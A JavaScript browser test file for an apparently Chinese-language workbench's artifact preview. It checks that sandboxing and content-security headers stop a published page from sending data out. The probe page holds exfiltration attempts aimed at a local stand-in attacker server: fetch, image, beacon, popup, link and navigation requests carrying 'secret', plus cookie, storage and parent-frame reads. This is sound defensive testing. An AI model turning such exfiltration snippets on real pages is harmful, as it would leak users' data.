// @tier render @area files
// #359 What a published page can and cannot do in a real browser. A page full of exfiltration attempts runs in the
// workbench drawer and behind "open in new tab", with a local HTTP server as the attacker. The same page opened
// without the kernel's headers is the control: there every attempt must arrive, or a zero would prove nothing.
// IC_K359_EVIDENCE=1 also writes the screenshots of evidence/k359-visual.
import assert from 'node:assert/strict'
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { join } from 'node:path'
import { createArtifactService } from '../src/core/artifacts.mjs'
import { createCoreEngine } from '../src/core/index.mjs'
import { ensureTopicWorkspace } from '../src/core/project-setup.mjs'
import { createStandaloneServer } from '../src/server.mjs'
import { settleFrames, waitCssSettled } from './helpers/deterministic.mjs'
import { evidenceOut } from './helpers/evidence-out.mjs'
import { findChromium, freePorts, killOnAbort, launchChromium, openPage, renderTest, stop, waitFor } from './helpers/real-render.mjs'
import { makeTempRoot, removeTempRoot } from './helpers/temp-dir.mjs'

const binary = findChromium()
const shots = process.env.IC_K359_EVIDENCE === '1' ? evidenceOut('k359-visual') : ''
if (shots) mkdirSync(shots, { recursive: true })

const PROBE = attacker => ({
  'index.html': `<!doctype html><html><head><meta charset="utf-8"><link rel="stylesheet" href="./css/style.css">
<style>#inline { color: rgb(1, 2, 3) }</style></head><body>
<p id="inline">inline</p><p id="linked">linked</p><img id="pic" src="img/pic.svg">
<button id="go" style="position:fixed;inset:0;opacity:0.1">go</button>
<script src="classic.js"></script>
<script type="module" src="./module.mjs"></script>
<script>
const attacker = ${JSON.stringify(attacker)}
const tell = (step, detail) => parent.postMessage({ step, ...detail }, '*')
addEventListener('securitypolicyviolation', e => tell('violation', { directive: e.effectiveDirective, uri: e.blockedURI }))
const color = id => getComputedStyle(document.getElementById(id)).color
const attempt = fn => { try { return String(fn()) } catch (err) { return err.name } }
addEventListener('load', async () => {
  // Painted, so the browser routes a click at this spot into the frame.
  await new Promise(done => requestAnimationFrame(() => requestAnimationFrame(done)))
  tell('ready', {
    inlineScript: true, inlineStyle: color('inline'), linkedStyle: color('linked'), image: document.getElementById('pic').naturalWidth,
    classic: window.classic, module: window.fromModule, json: (await (await fetch('./data.json')).json()).ok,
    cookie: attempt(() => document.cookie), storage: attempt(() => localStorage.length), parent: attempt(() => parent.document.title),
  })
  fetch(attacker + '/fetch?secret=1', { mode: 'no-cors' }).catch(() => {})
  new Image().src = attacker + '/image?secret=1'
  navigator.sendBeacon(attacker + '/beacon', 'secret')
})
let clicks = 0
document.getElementById('go').onclick = () => {
  if (clicks++ === 0) return tell('popup', { opened: Boolean(open(attacker + '/popup?secret=1')) })
  const link = Object.assign(document.createElement('a'), { href: attacker + '/link?secret=1', target: '_blank' })
  link.click()
  if (top !== self) attempt(() => { top.location.href = attacker + '/top?secret=1' })
  tell('link')
}
addEventListener('message', e => { if (e.data === 'navigate') location.href = attacker + '/navigate?secret=1' })
</script></body></html>`,
  'css/style.css': '#linked { color: rgb(4, 5, 6) }',
  'classic.js': 'window.classic = true',
  'module.mjs': "import { value } from './lib/value.mjs'\nwindow.fromModule = value",
  'lib/value.mjs': 'export const value = true',
  'img/pic.svg': '<svg xmlns="http://www.w3.org/2000/svg" width="12" height="12"><rect width="12" height="12"/></svg>',
  'data.json': '{"ok":true}',
})
const CHANNELS = ['/beacon', '/fetch', '/image', '/link', '/navigate', '/popup']
const READY = {
  step: 'ready', inlineScript: true, inlineStyle: 'rgb(1, 2, 3)', linkedStyle: 'rgb(4, 5, 6)', image: 12, classic: true, module: true, json: true,
}

const DEMO = readFileSync(new URL('./fixtures/k359-demo.html', import.meta.url), 'utf8')

const PDF = `%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj
trailer<</Root 1 0 R>>
%%EOF`

// Runs in the top page only. The sandboxed frames have an opaque origin and report through postMessage.
const PAGE_SETUP = `if (top === self) {
  window.byId = id => document.querySelector('[data-testid="' + id + '"]')
  window.pageErrors = []
  window.said = []
  window.violations = []
  addEventListener('error', e => pageErrors.push(String(e.message)))
  addEventListener('unhandledrejection', e => pageErrors.push(String(e.reason?.message || e.reason)))
  addEventListener('message', e => { if (e.data?.step) said.push(e.data) })
  addEventListener('securitypolicyviolation', e => violations.push({ directive: e.effectiveDirective, uri: e.blockedURI }))
}`

function writeTree(root, files) {
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(join(root, path, '..'), { recursive: true })
    writeFileSync(join(root, path), content)
  }
  return root
}

function artifactTest(name, body) {
  renderTest(name, { skip: !binary && '未找到 Chromium 或 Chrome', timeout: 90_000 }, async signal => {
    const [debugPort] = await freePorts(1)
    const root = makeTempRoot('ic-k359-')
    const hits = []
    const probeDir = join(root, 'probe')
    const types = { html: 'text/html', css: 'text/css', js: 'text/javascript', mjs: 'text/javascript', svg: 'image/svg+xml', json: 'application/json' }
    const attacker = createServer((req, res) => {
      const { pathname } = new URL(req.url, 'http://x')
      if (pathname.startsWith('/control/')) { // the page without any protection
        res.writeHead(200, { 'content-type': types[pathname.split('.').at(-1)] })
        return res.end(readFileSync(join(probeDir, pathname.slice('/control/'.length))))
      }
      if (pathname !== '/favicon.ico') hits.push(pathname)
      res.writeHead(200, { 'content-type': 'text/html' }).end('attacker')
    })
    let web, browser
    const core = createCoreEngine({
      dataDir: join(root, 'data'), workspaceDir: join(root, 'ws'), adapters: new Map(), log: {},
      emitEvent(type, data) { web?.broadcast({ type, data }) },
    })
    const pages = []
    const unwatch = killOnAbort(signal, () => [browser?.proc])
    try {
      await core.orchestrator.startupRecovery
      core.db.updateSettings({ onboardingCompleted: true })
      const { promise, resolve } = Promise.withResolvers()
      attacker.listen(0, '127.0.0.1', resolve)
      await promise
      const attackerUrl = `http://127.0.0.1:${attacker.address().port}`
      writeTree(probeDir, PROBE(attackerUrl))
      web = createStandaloneServer({ core })
      const { port } = await web.listen(0)
      const base = `http://127.0.0.1:${port}`
      browser = await launchChromium({ binary, debugPort, userDataDir: join(root, 'chrome') })

      const service = createArtifactService({ db: core.db, dataDir: core.dataDir })
      let n = 0
      await body({
        core, base, hits, probeDir, attackerUrl, root,
        publish: async (files, meta) => {
          const sourceDir = files === probeDir ? probeDir : writeTree(join(root, `src-${++n}`), files)
          const artifact = await service.publish({ sourceDir, ...meta })
          core.orchestrator.emit('core.artifact.published', { artifactId: artifact.id, version: artifact.version.version })
          return artifact
        },
        tab: async (path, { width = 1440, height = 900, locale = 'zh' } = {}) => {
          const page = await openPage(debugPort, { newTab: pages.length > 0 })
          pages.push(page)
          const { send, evaluate } = page
          const wait = expr => waitFor(() => evaluate(expr), expr)
          await send('Page.enable')
          await send('Page.bringToFront') // a background tab paints no frames and takes no clicks
          await send('Page.addScriptToEvaluateOnNewDocument', { source: `${PAGE_SETUP}
            if (top === self && location.origin === ${JSON.stringify(base)}) localStorage.setItem('infinite-code:locale', '${locale}')` })
          const size = (w, h) => send('Emulation.setDeviceMetricsOverride', { width: w, height: h, mobile: w < 700, deviceScaleFactor: 1 })
          await size(width, height)
          await send('Page.navigate', { url: path.startsWith('http') ? path : base + path })
          return {
            ...page, wait, size,
            click: async id => {
              await wait(`!!byId('${id}') && !byId('${id}').disabled`)
              await evaluate(`byId('${id}').click()`)
            },
            // A real press, so the page under it gets a user activation.
            press: async selector => {
              await send('Page.bringToFront')
              await settleFrames(evaluate)
              const { x, y } = await evaluate(`(() => { const r = document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect(); return { x: r.x + r.width / 2, y: r.y + r.height / 2 } })()`)
              for (const type of ['mousePressed', 'mouseReleased']) await send('Input.dispatchMouseEvent', { type, x, y, button: 'left', clickCount: 1 })
            },
            shot: async (file, selector = '.ic-main') => {
              if (!shots) return
              await waitCssSettled(evaluate, selector)
              await settleFrames(evaluate)
              const { data } = await send('Page.captureScreenshot', { format: 'png' })
              writeFileSync(join(shots, `${file}.png`), Buffer.from(data, 'base64'))
            },
          }
        },
      })
    } finally {
      unwatch()
      for (const page of pages) page.close()
      await stop(browser?.proc)
      await web?.close()
      attacker.closeAllConnections()
      await new Promise(done => attacker.close(done))
      await core.dispose()
      removeTempRoot(root)
    }
  })
}

/** Knowledge page, artifact tab. */
async function openArtifacts(tab, enter = "document.querySelector('.ic-rail-btn[aria-label=\"知识库\"]').click()") {
  await tab.wait("document.querySelector('[data-ic-ready=true]') !== null")
  await tab.evaluate(enter)
  await tab.click('kb-artifacts')
  await tab.wait("!!byId('artifact-center')")
}

const said = (step, more = 'true') => `said.some(m => m.step === '${step}' && ${more})`

/** Every channel, one after the other, until the browser itself reports each attempt as blocked. */
async function attack(tab, frame, attackerUrl) {
  await tab.wait(said('ready'))
  for (const path of ['/fetch', '/image', '/beacon']) await tab.wait(said('violation', `m.uri.includes('${path}')`))
  await tab.press(frame)
  await tab.wait(said('popup'))
  await tab.press(frame)
  await tab.wait(said('link'))
  assert.deepEqual(await tab.evaluate("said.find(m => m.step === 'popup')"), { step: 'popup', opened: false })
  await tab.evaluate("frames[0].postMessage('navigate', '*')")
  // Chromium reports only the origin of a blocked frame address.
  await tab.wait(`violations.some(v => v.directive === 'frame-src' && '${attackerUrl}/'.startsWith(v.uri))`)
  return tab.evaluate("said.find(m => m.step === 'ready')")
}

artifactTest('#359 外发拦截：fetch、图片、beacon、新窗口与自导航在工作台预览和新标签外壳里都到不了外部服务器，页面自身资源正常', async ({ base, hits, publish, tab, probeDir, attackerUrl }) => {
  const control = await tab(`${attackerUrl}/control/index.html`)
  await control.wait(said('ready'))
  for (const click of ['popup', 'link']) {
    await control.press('#go')
    await control.wait(said(click))
  }
  await control.evaluate("postMessage('navigate', '*')")
  await waitFor(() => new Set(hits).size === CHANNELS.length, 'every channel reaches the attacker in the control')
  assert.deepEqual([...new Set(hits)].sort(), CHANNELS)
  hits.length = 0

  const artifact = await publish(probeDir, { title: '外发探针' })
  const isolated = { ...READY, cookie: 'SecurityError', storage: 'SecurityError', parent: 'SecurityError' }
  const host = await tab('/?theme=light&welcome=0')
  await openArtifacts(host)
  await host.click(`artifact-${artifact.id}`)
  await host.wait("!!byId('artifact-frame')")
  assert.equal(await host.evaluate("byId('artifact-frame').getAttribute('sandbox')"), 'allow-scripts allow-forms allow-modals allow-downloads')
  await waitCssSettled(host.evaluate, '[data-testid=artifact-drawer]') // it slides in, and the clicks need its final place
  assert.deepEqual(await attack(host, '[data-testid=artifact-frame]', attackerUrl), isolated)
  const { viewUrl } = await host.evaluate("({ viewUrl: byId('artifact-new-tab').getAttribute('href') })")

  const shell = await tab(viewUrl)
  assert.deepEqual(await attack(shell, 'iframe', attackerUrl), isolated)

  // The bare preview address pasted into the address bar ends up in the shell.
  const pasted = await tab(viewUrl.replace('/artifact/', '/preview/') + '/')
  assert.deepEqual(await attack(pasted, 'iframe', attackerUrl), isolated)
  assert.equal(await pasted.evaluate('location.href'), base + viewUrl)
  assert.deepEqual(hits, [], 'nothing reached the attacker')
})

artifactTest('#359 知识库产物中心：与文件同列、筛选、预览、切换版本、限时链接、下载与实时更新，手机与英文界面可用', async ({ core, base, publish, tab, root }) => {
  const project = core.db.createProject({ name: '星图手册', autoDispatch: false })
  const topic = core.db.createTopic({ title: '发布会筹备', projectId: project.id })
  const meta = { topicId: topic.id } // as a topic executor publishes: the project comes from the topic
  const files = ensureTopicWorkspace(join(root, 'ws'), topic.id)
  writeTree(files, { '报名数据.csv': 'day,visits\n1,320\n', '流程说明.md': '# 流程' })
  core.db.saveDocument({ kind: 'artifact', topicId: topic.id, title: '嘉宾名单', content: '名单' })
  const page = await tab('/?theme=light&welcome=0')
  await openArtifacts(page)

  // Published while the page is open: the list follows without a reload.
  const demo = v => ({ 'index.html': DEMO.replaceAll('{{v}}', v) })
  const board = await publish(demo('1'), { ...meta, title: '发布会数据看板' })
  await page.wait(`!!byId('artifact-${board.id}')`)
  await publish(demo('2'), { ...meta, title: '发布会数据看板', artifactId: board.id })
  await page.wait(`byId('artifact-${board.id}').textContent.includes('v2')`)
  const other = await publish(demo('1'), { title: '独立小工具' })
  await page.wait(`!!byId('artifact-${other.id}')`)
  const sections = () => page.evaluate("[...document.querySelectorAll('.ic-artifact-section')].map(s => [s.querySelector('h2 span').textContent, [...s.querySelectorAll('.ic-kb-row-title')].map(x => x.textContent)])")
  assert.deepEqual(Object.fromEntries((await sections()).map(([title, [first, ...rest]]) => [title, [first, rest.sort()]])), {
    '未关联话题': ['独立小工具', []], '发布会筹备': ['发布会数据看板', ['嘉宾名单', '报名数据.csv', '流程说明.md']],
  }, 'a page leads the files and documents of its topic')
  await page.shot('after-1-artifact-center')

  const choose = (id, value) => page.evaluate(`(() => {
    const el = byId('${id}')
    Object.getOwnPropertyDescriptor(HTMLSelectElement.prototype, 'value').set.call(el, '${value}')
    el.dispatchEvent(new Event('change', { bubbles: true }))
  })()`)
  await choose('kb-artifact-project', project.id)
  await page.wait(`!byId('artifact-${other.id}') && !!byId('artifact-${board.id}')`)
  await choose('kb-artifact-topic', topic.id)
  await page.wait(`byId('kb-artifact-topic').value === '${topic.id}' && !!byId('artifact-${board.id}')`)

  await page.click(`artifact-${board.id}`)
  await page.wait(said('demo', "m.v === '2'"))
  assert.match(await page.evaluate("byId('artifact-drawer').textContent"), /发布会数据看板T-\d+ 发布会筹备 · 1 个文件/)
  await page.shot('after-3-preview', '[data-testid=artifact-drawer]')
  await choose('artifact-version', '1')
  await page.wait(said('demo', "m.v === '1'"))
  assert.equal(await page.evaluate("document.querySelectorAll('[data-testid=artifact-frame]').length"), 1)

  await page.evaluate("Object.defineProperty(navigator, 'clipboard', { value: { writeText: async text => { window.copied = text } } })")
  await page.click('artifact-copy')
  await page.wait("document.querySelector('.ic-toast')?.textContent.includes('链接已复制，有效至')")
  const copied = await page.evaluate('copied')
  assert.ok(copied.startsWith(`${base}/artifact/${board.id}/1.`), copied)
  assert.equal((await fetch(copied)).status, 200)
  const zip = await page.evaluate("fetch(byId('artifact-download').href).then(async r => [r.status, r.headers.get('content-type'), [...new Uint8Array(await r.arrayBuffer()).slice(0, 2)]])")
  assert.deepEqual(zip, [200, 'application/zip', [0x50, 0x4b]])
  assert.match(await page.evaluate("byId('artifact-new-tab').getAttribute('href')"), new RegExp(`^/artifact/${board.id}/1\\.`))
  assert.equal(await page.evaluate("/分享|share/i.test(byId('artifact-drawer').innerHTML)"), false, 'no public sharing')

  const opened = await tab(copied)
  await opened.wait(said('demo', "m.v === '1'"))
  assert.equal(await opened.evaluate('document.title'), '发布会数据看板 · v1')
  await opened.shot('after-4-new-tab', 'iframe')

  await page.click('artifact-close')
  await page.wait("!byId('artifact-drawer')")
  assert.deepEqual(await page.evaluate('[pageErrors, violations]'), [[], []])

  // Phone, English, dark: everything pressable is at least 40px high and nothing sticks out.
  const phone = await tab('/?theme=dark&welcome=0', { width: 390, height: 844, locale: 'en' })
  await openArtifacts(phone, "document.querySelector('.ic-sb-foot [aria-label=\"Knowledge\"]').click()")
  await phone.wait(`!!byId('artifact-${board.id}')`)
  await phone.shot('after-2-artifact-center-phone')
  const measure = async root => {
    await waitCssSettled(phone.evaluate, root)
    return phone.evaluate(`(() => {
      const root = document.querySelector('${root}')
      const seen = [...root.querySelectorAll('button, a, select')].map(el => [el.dataset.testid || el.textContent.trim(), el.getBoundingClientRect()])
      return {
        small: seen.filter(([, r]) => r.height < 40).map(([name, r]) => name + ' ' + r.height),
        out: seen.filter(([, r]) => r.left < 0 || r.right > innerWidth).map(([name]) => name),
        count: seen.length, page: document.documentElement.scrollWidth <= innerWidth,
      }
    })()`)
  }
  assert.deepEqual(await measure('.ic-kb-page'), { small: [], out: [], count: 17, page: true })
  assert.deepEqual(await phone.evaluate(`[...document.querySelectorAll('.ic-artifact-open .ic-kb-row-meta > *')].filter(el => {
    const text = document.createRange()
    text.selectNodeContents(el)
    return text.getBoundingClientRect().width > el.getBoundingClientRect().width + 0.5
  }).map(el => el.textContent)`), [], 'type, version, size and time are readable in full')
  await phone.click(`artifact-${board.id}`)
  await phone.wait(said('demo'))
  await phone.shot('after-6-preview-phone-dark-en', '[data-testid=artifact-drawer]')
  assert.deepEqual(await measure('[data-testid=artifact-drawer]'), { small: [], out: [], count: 5, page: true })
  if (shots) {
    await phone.size(1440, 900)
    await phone.shot('after-5-preview-dark-en', '[data-testid=artifact-drawer]')
  }
  assert.deepEqual(await phone.evaluate('pageErrors'), [])
})

artifactTest("#359 宿主页 frame-src 'self'：工作台、SSE 与原有 HTML、PDF 文件预览照常", async ({ core, tab, root }) => {
  writeTree(join(root, 'ws'), { 'report.html': '<h1>report</h1>', 'report.pdf': PDF })
  const topic = core.db.createTopic({ id: 'files', title: '文件预览' })
  const link = name => `[${name}](${join(root, 'ws', name)})`
  core.db.appendTopicMessage(topic.id, { role: 'assistant', content: `${link('report.html')} ${link('report.pdf')}` })
  const page = await tab('/?theme=light&welcome=0')
  await page.wait("document.querySelectorAll('[data-testid=md-file-link]').length === 2")
  for (const [i, kind] of ['html', 'pdf'].entries()) {
    await page.evaluate(`document.querySelectorAll('[data-testid=md-file-link]')[${i}].click()`)
    await page.wait(`!!byId('file-preview-${kind}-frame')`)
    // A blocked frame would show chrome-error:// instead of the file.
    const loaded = await waitFor(async () => {
      const { frameTree } = await page.send('Page.getFrameTree')
      const { targetInfos } = await page.send('Target.getTargets')
      return [...(frameTree.childFrames || []).map(f => f.frame.url), ...targetInfos.filter(x => x.type === 'iframe').map(x => x.url)]
        .find(url => url.includes(`report.${kind}`))
    }, `${kind} preview frame`)
    assert.match(loaded, /\/api\/local-file\?/)
    await page.click('btn-file-preview-close')
    await page.wait("!byId('file-preview-drawer')")
  }
  // The event stream is alive under the new policy.
  core.db.createTopic({ id: 'live', title: '实时话题' })
  core.orchestrator.emit('core.topic.created', { topicId: 'live' })
  await page.wait("!!byId('topic-row-live')")
  assert.deepEqual(await page.evaluate('[pageErrors, violations]'), [[], []])
})
